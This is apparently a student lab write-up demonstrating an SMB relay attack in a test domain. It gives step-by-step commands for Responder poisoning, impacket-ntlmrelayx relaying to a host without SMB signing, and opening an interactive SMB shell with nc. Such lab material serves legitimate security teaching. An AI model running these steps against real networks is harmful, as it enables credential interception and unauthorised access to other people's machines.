# SMB Relay Attack Demonstration (Assignment 3)

**Lab Setup (Domain: `surya.com` | All VMs pingable)**
- **DC / Victim Client (Windows Server 2016):** `192.168.10.1` *(SMB signing ON by default)*
- **Target (Windows 10):** `192.168.10.2` *(SMB signing OFF by default)*
- **Attacker (Kali Linux):** `192.168.10.3`

**Exam Key Points:** Relays live NTLMv2 authentication without cracking hashes (Responder intercepts/proxies > `ntlmrelayx` authenticates to target). Requires **SMB signing disabled/optional** on the target—so Windows 10 is the target and Server acts as the victim client.

## 1. Set Target (Kali)
`echo "192.168.10.2" > target.txt` > `cat target.txt`

## 2. Configure Responder (Kali)
`sudo nano /etc/responder/Responder.conf` > Turn **Off** `SMB`, `HTTP`, and `HTTPS` > Save & Exit

## 3. Start Responder (Kali — Tab 1)
`sudo responder -I eth0 -dw` *(enables DHCP/WPAD poisoning)*

## 4. Start NTLMRelayx (Kali — Tab 2)
`sudo impacket-ntlmrelayx -tf target.txt -smb2support -i` *(ignore Python errors; `-i` holds interactive session)*

## 5. Trigger Authentication (Windows Server as Client)
`Win + R` > Type `\\randomdir` (non-existent share) > Enter

## 6. Access Interactive SMB Shell (Kali — Tab 3)
Confirm Tab 2 shows `Started interactive SMB client shell via TCP on 127.0.0.1:11000` > Run `nc 127.0.0.1 11000` > Type `help`
